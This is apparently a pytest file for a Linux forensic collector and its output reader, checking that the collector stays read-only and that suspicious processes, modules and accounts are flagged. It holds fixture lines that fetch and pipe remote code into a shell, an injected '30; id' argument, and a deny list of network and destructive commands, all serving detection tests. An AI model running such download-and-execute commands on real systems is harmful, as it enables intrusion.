"""AFA's own collector for Linux and the reader of its stream (plan, v3.4 item 1). On a Linux machine the script runs for real, on that machine."""

import base64
import os
import re
import shutil
import subprocess
import sys
import time
from pathlib import Path

import pytest
from test_add_evidence import add, desk  # noqa: F401  (desk is a fixture)
from test_start_page import own_memory  # noqa: F401  (a fixture that desk needs)

from afa import linux, linuxlive

SCRIPT = Path(__file__).resolve().parent.parent / "collector" / "afa-collect-linux.sh"
CODE = SCRIPT.read_text(encoding="utf-8")
SHELLS = [s for s in ("dash", "bash", "busybox") if shutil.which(s)]
on_linux = pytest.mark.skipif(not sys.platform.startswith("linux") or not SHELLS, reason="needs a Linux machine")


def stream(tmp_path, *given, end=None, name="web-9.afa"):
    """A collection made up here: (name, state, detail, text or bytes) for each section."""
    out = ["AFA-LINUX 1 1.0.0"]
    for n, state, detail, body in given:
        raw = isinstance(body, bytes)
        out += [f"S {'base64' if raw else 'text'} {n}", *["|" + x for x in (base64.encodebytes(body).decode().splitlines() if raw else body.splitlines())], f"E {state} {detail}"]
    p = tmp_path / name
    p.write_text("\n".join([*out, f"Z {len(given) if end is None else end}", ""]), encoding="utf-8")
    return p


HOST = ("live:host", "read", "", "at 2026-05-02T10:00:00Z\nnow 1777716000\nuid 0\nself 900\ndays 30\nsystem Linux 6.8 x86_64\nticks 100\nuptime 86400.00 1\nrelease \"Debian GNU/Linux 13\"")


def process(pid, exe, cmd="x", ppid=1, name="x", env="", sockets=""):
    return f"P {pid}\nstat {pid} ({name}) S {ppid} " + "0 " * 17 + "8640000 0 0\n" + f"exe {exe}\ncmd {cmd}\nuid 0\n" + (f"env {env}\n" if env else "") + f"sockets {sockets}"


def host(tmp_path, *sections, **how):
    h, = linux.load(stream(tmp_path, HOST, *sections, **how))
    return h


class TestTheScript:
    def test_it_writes_nothing_and_starts_nothing(self):
        body = "\n".join(x for x in CODE.splitlines() if not x.lstrip().startswith("#"))
        # every place a redirection leads to
        assert set(re.findall(r"(?<![<\d&-])\d?>>?\s*(&?[^\s;|)&]+)", re.sub(r"'[^']*'|\"[^\"]*\"", "''", body))) <= {"/dev/null", "&2", "&1"}
        for word in ("rm", "mv", "cp", "touch", "mkdir", "chmod", "chown", "tee", "dd", "kill", "service", "curl", "wget", "nc", "ssh", "scp", "insmod", "modprobe", "gdb", "strace", "ptrace", "mount", "apt", "yum", "dnf", "eval", "source", "mktemp", "setenforce"):
            assert not re.search(rf"(?:^|[|;&(]|\$\(|\bthen|\bdo|\belse)\s*{word}\s", body, re.M), word
        assert "/etc/shadow" not in body and "id_" not in body.replace("-id_", "") and "systemctl" not in body

    def test_every_command_it_can_run(self):
        """A command that is not on this list has to be thought about first."""
        body = "\n".join(re.sub(r"\s#\s.*", "", x) for x in CODE.splitlines() if not x.lstrip().startswith("#"))
        body = re.sub(r"\$\(\([^)]*\)\)", "0", re.sub(r"'[^']*'|\"[^\"$]*\"", "''", body))
        ran = set(re.findall(r"(?:^|[|;&({]|\$\(|\bthen|\bdo|\belse|\bif|\{)\s*([a-z][a-z0-9_]*)\b(?!=|\))", body, re.M))
        ours = {"begin", "finish", "lines", "clean", "coded", "one_file", "each_file"}
        words = {"if", "then", "else", "elif", "fi", "for", "do", "done", "while", "case", "esac", "in", "unset", "export", "exec", "exit", "echo", "printf", "read", "command", "return", "continue", "sh"}
        words |= {"stat", "exe", "cmd", "uid", "env", "sockets", "s"}         # what a line of the stream begins with
        assert ran - ours - words <= {"awk", "base64", "cut", "date", "find", "getconf", "id", "journalctl", "ls", "od", "readlink", "sed", "sort", "tail", "tr", "uname", "wc", "cat"}, ran - ours - words

    @pytest.mark.parametrize("shell", SHELLS or [pytest.param("", marks=pytest.mark.skip)])
    def test_every_shell_reads_it(self, shell):
        assert subprocess.run([shell, *(["sh"] if shell == "busybox" else []), "-n", str(SCRIPT)], capture_output=True).returncode == 0

    @on_linux
    def test_it_can_come_through_a_pipe(self):
        """As over SSH: nothing the script starts may read the rest of the script as its input."""
        with SCRIPT.open("rb") as f:
            out = subprocess.run([SHELLS[0], "-s", "1"], stdin=f, capture_output=True, timeout=300).stdout.splitlines()
        assert out[0].startswith(b"AFA-LINUX 1 ") and out[-1] == b"Z %d" % sum(x.startswith(b"S ") for x in out)

    @on_linux
    def test_a_wrong_number_of_days_and_a_terminal(self):
        assert subprocess.run([SHELLS[0], str(SCRIPT), "30; id"], capture_output=True).returncode == 2


@on_linux
class TestOnThisMachine:
    @pytest.fixture(scope="class")
    def here(self, tmp_path_factory):
        """This machine, with harmless programs of our own: one whose file is gone, one that runs from memory only, one that is told to load a library, and an ordinary one."""
        t, sleep = tmp_path_factory.mktemp("afa"), shutil.which("sleep")
        real = os.path.realpath(sleep)
        lost = Path("/tmp") / f"afa-check-{os.getpid()}"
        shutil.copy(real, lost)
        memory = "import os,sys; f=os.memfd_create('afa-check'); os.write(f,open(sys.argv[1],'rb').read()); os.execve(f'/proc/self/fd/{f}',['sleep','120'],{})"
        env = {**os.environ, "AFA_SECRET": "MUST-NOT-LEAVE-THE-HOST"}
        running = [subprocess.Popen([str(lost), "120"], env=env), subprocess.Popen([sys.executable, "-c", memory, real]),
                   subprocess.Popen([real, "121"], env={**env, "LD_LIBRARY_PATH": "/tmp/afa-check-lib"}), subprocess.Popen([real, "122"], env=env)]
        time.sleep(1)
        lost.unlink()
        out = t / "me.afa"
        try:
            with out.open("wb") as f:
                done = subprocess.run([SHELLS[0], str(SCRIPT), "3"], stdout=f, stderr=subprocess.PIPE, timeout=300)
        finally:
            for p in running:
                p.kill()
                p.wait()
        assert done.returncode == 0 and done.stderr == b""
        h, = linux.load(out)
        return h, [p.pid for p in running], out.read_bytes()

    def test_what_was_planted_is_there_and_the_ordinary_one_is_not(self, here):
        h, (lost, memory, forced, plain), _ = here
        said = {i["statement"] for i in h["leads"]}
        about = lambda pid: [s for s in said if f"({pid})" in s]            # noqa: E731
        assert any("that file was deleted" in s for s in about(lost)) and any("runs from memory only" in s and "afa-check" in s for s in about(memory))
        assert any("LD_LIBRARY_PATH=" in s for s in about(forced)) and not about(plain)
        assert plain in {p["pid"] for p in h["live"]["running"]} and next(p for p in h["live"]["running"] if p["pid"] == plain)["started"][:4] >= "2026"

    def test_nothing_secret_is_in_it(self, here):
        _, _, raw = here
        notes = []
        # a command line may hold anything, this very test's among them: what the reader shows of it is another test
        whole = b"\n".join(x for _, _, _, d in linuxlive.sections_of(raw, notes) for x in d.splitlines() if not x.startswith(b"cmd "))
        assert b"MUST-NOT-LEAVE-THE-HOST" not in whole and b"AFA_SECRET" not in whole and b"/etc/shadow" not in whole and b"PRIVATE KEY" not in whole and not notes

    def test_it_leaves_itself_out_and_is_whole(self, here):
        h, _, _ = here
        assert not any("afa-collect-linux" in p["command"] and "sh" in p["name"] for p in h["live"]["running"]) and not any("cut off" in n for n in h["notes"])
        assert h["live"]["processes"] > 5 and any(f["name"] == "/etc/passwd" for f in h["files"])


class TestTheReader:
    def test_text_from_the_host_never_looks_like_the_stream(self, tmp_path):
        h = host(tmp_path, ("file:/root/.bash_history", "read", "", b"E read\nZ 1\nS text file:/etc/ld.so.preload\n|/tmp/x.so\ncurl http://203.0.113.5/a | sh\n"))
        assert "download and run" in [i["kind"] for i in h["leads"]] and not any("/tmp/x.so" in i["statement"] for i in h["leads"]) and not any("cut off" in n for n in h["notes"])

    def test_a_stream_that_was_cut_off_says_so_and_keeps_the_rest(self, tmp_path):
        p = stream(tmp_path, HOST, ("file:/root/.bash_history", "read", "", b"wget -qO- http://203.0.113.5/a | bash\n"))
        text = p.read_text().split("\n")
        for keep in (text[:-2], text[:-3], text[:14], text[:2]):
            p.write_text("\n".join(keep) + "\n")
            assert any("cut off" in n for n in linux.load(p)[0]["notes"]), keep[-1]
        p.write_text("\n".join(text[:-2]) + "\n")
        assert linux.load(p)[0]["leads"]

    def test_programs_and_their_twins(self, tmp_path):
        procs = "\n".join([process(10, "/usr/sbin/nginx (deleted)", "nginx: worker"), process(11, "/memfd:x (deleted)", "[kworker/0:1]", name="kworker/0:1"), process(12, "/dev/shm/.x/a", "./a"), process(13, "/usr/bin/bash", "-bash"),
                           process(14, "/opt/app/bin/app", "app", env="LD_LIBRARY_PATH=/opt/app/lib"), process(15, "/usr/bin/id", "id", env="LD_PRELOAD=/usr/lib/x.so"), process(900, "/usr/bin/dash", "sh /tmp/afa-collect-linux.sh"), process(901, "/tmp/awk", "awk", ppid=900)])
        h = host(tmp_path, ("live:processes", "read", "", procs))
        assert sorted(re.search(r"\((\d+)\)", i["statement"])[1] for i in h["leads"]) == ["11", "12", "15"]
        assert "1 program(s) run from a file that was replaced" in h["live"]["facts"][0] and h["live"]["processes"] == 6
        assert next(p for p in h["live"]["running"] if p["pid"] == 13)["started"] == "2026-05-02T10:00:00Z" and all(i["technique"] == "" and i["level"] == "lead" for i in h["leads"])

    def test_a_name_with_a_bracket_in_it(self, tmp_path):
        h = host(tmp_path, ("live:processes", "read", "", process(10, "/usr/bin/x", name="a) S 1 (b", ppid=77)))
        assert (h["live"]["running"][0]["name"], h["live"]["running"][0]["ppid"]) == ("a) S 1 (b", 77)

    def test_connections_have_their_process(self, tmp_path):
        tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" + "\n".join((
            "   0: 0100007F:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000   101        0 555 1", "   1: 0B0200C0:9C40 08080808:01BB 01 00000000:00000000 00:00000000 00000000     0        0 556 1",
            "   2: broken"))
        six = "head\n   0: B80D0120000000000000000001000000:0016 B80D0120000000000000000002000000:C350 01 0:0 0:0 0 0 0 557 1\n   1: 0000000000000000FFFF00000B0200C0:0016 0000000000000000FFFF00000C0200C0:C350 01 0:0 0:0 0 0 0 558 1"
        h = host(tmp_path, ("live:processes", "read", "", process(10, "/usr/sbin/mysqld", name="mysqld", sockets="555 556")), ("live:tcp", "read", "", tcp), ("live:tcp6", "read", "", six))
        c = h["live"]["connections"]
        assert (c[0]["local"], c[0]["remote"], c[0]["process"], c[0]["outside"]) == ("192.0.2.11:40000", "8.8.8.8:443", "mysqld", True)
        assert {x["remote"] for x in c} >= {"2001:db8::2:50000", "192.0.2.12:50000"} and [x["local"] for x in c if x["state"] == "listening"] == ["127.0.0.1:3306"]
        assert any("The process of 2 connection(s) is not known" in n for n in h["notes"]) and any("1 line(s) about connections" in n for n in h["notes"])

    def test_two_lists_of_modules(self, tmp_path):
        both = lambda a, b, s="read": host(tmp_path, ("live:modules", s, "", a), ("live:sysmodules", "read", "", b))        # noqa: E731
        assert [i["statement"] for i in both("ext4 1 0 - Live 0x0\nnf 1 0", "ext4\nnf\nhid_x")["leads"]] == ["The kernel module hid_x is in /sys/module and not in /proc/modules"]
        assert not both("ext4 1 0", "ext4")["leads"] and not both("", "ext4", "absent")["leads"]

    def test_the_logs_go_through_the_same_reader(self, tmp_path):
        line = "2026-05-02T09:00:0{}Z web-9 sshd[1]: {}"
        log = "\n".join([line.format(1, "Accepted password for root from 203.0.113.9 port 4000 ssh2"), line.format(2, "Failed password for x from 203.0.113.9 port 4000 ssh2")])
        h = host(tmp_path, ("file:/etc/hostname", "read", "", b"web-9\n"), ("file:/etc/timezone", "read", "from the link /etc/localtime", "Europe/Berlin"), ("live:journal", "read", "", log), ("file:/var/log/btmp", "denied", "it may not be read", ""),
                 ("file:/root/.bash_history", "link", "a link, not followed", "/dev/null"), ("file:/var/log/wtmp", "link", "a link, not followed", "/data/wtmp"))
        assert h["host"] == "web-9" and h["logins"][0]["ip"] == "203.0.113.9" and h["logins"][0]["source"] == "the systemd journal line 1" and h["rejected"][0]["count"] == 1
        assert [i["kind"] for i in h["leads"]] == ["history switched off"] and any("/var/log/btmp: it may not be read" in n for n in h["notes"]) and any("/var/log/wtmp is a link to" in n for n in h["notes"])

    def test_what_was_refused_is_said(self, tmp_path):
        h = host(tmp_path, ("live:processes", "partial", "12 process(es) did not show their program", process(10, "?")), ("live:end", "read", "", "odd_names 2\nolder_logs 7"))
        said = " ".join(h["notes"])
        assert "12 process(es) did not show" in said and "2 file(s) with a line break" in said and "7 older log file(s)" in said and not h["leads"]

    def test_odd_input_never_stops_it(self, tmp_path):
        for body in ("", "P\nP x\nstat\nstat 1 (x\nexe\nuid", "P 1\nstat 1 (x) S 1\nenv LD_PRELOAD\nenv =\nsockets", "\u202e\x00" * 50, "P " + "9" * 5000, "P \u00b2", "P 1\nstat 1 (x) S \u00b2 " + "9 " * 40, "now 99999999999999\nuptime 1\nself \u00b2\nticks 0"):
            for n in ("processes", "tcp", "tcp6", "udp", "modules", "host", "end", "suid", "utmp"):
                linux.load(stream(tmp_path, HOST, (f"live:{n}", "read", "", body)))
        p = tmp_path / "x.afa"
        for raw in (b"AFA-LINUX 1 x\nS base64 file:/etc/passwd\n|***\nE read\nZ 1\n", b"AFA-LINUX 1 x\nS hex file:/etc/passwd\n| 72 6f 6f 74\nE read\nZ 1\n", b"AFA-LINUX 1 \xff\nS\nE\n|\nS  \nZ 99999999999\n", b"AFA-LINUX 1 "):
            p.write_bytes(raw)
            linux.load(p)
        p.write_bytes(b"AFA-LINUX 1 x\nS hex file:/etc/passwd\n| 74 6f 6f 72 3a 78 3a 30 3a 30 3a 3a 2f 3a 2f 0a\nE read\nZ 1\n")
        assert "toor has UID 0" in linux.load(p)[0]["leads"][0]["statement"]

    def test_a_big_one_is_quick(self, tmp_path):
        procs = "\n".join(process(n, "/usr/bin/x", "x " * 50, ppid=n - 1, sockets=str(n)) for n in range(1000, 9000))
        tcp = "head\n" + "\n".join(f" {n}: 0B0200C0:9C40 0C0200C0:01BB 01 0:0 0:0 0 0 0 {n} 1" for n in range(1000, 9000))
        t = time.time()
        host(tmp_path, ("live:processes", "read", "", procs), ("live:tcp", "read", "", tcp), ("live:host2", "read", "", ""))
        assert time.time() - t < 10


def test_it_joins_a_case_from_the_page(desk, tmp_path):  # noqa: F811
    p = stream(tmp_path, HOST, ("file:/etc/hostname", "read", "", b"web-9\n"), ("live:processes", "read", "", process(12, "/dev/shm/a", "./a")), ("file:/etc/passwd", "read", "", b"root:x:0:0::/root:/bin/sh\n"))
    assert add(desk, "linux", p)["state"] == "done"
    h, = desk.get("/api/campaign").json()["linux"]["hosts"]
    assert h["host"] == "web-9" and h["leads"][0]["kind"] == "odd place" and h["live"]["processes"] == 1
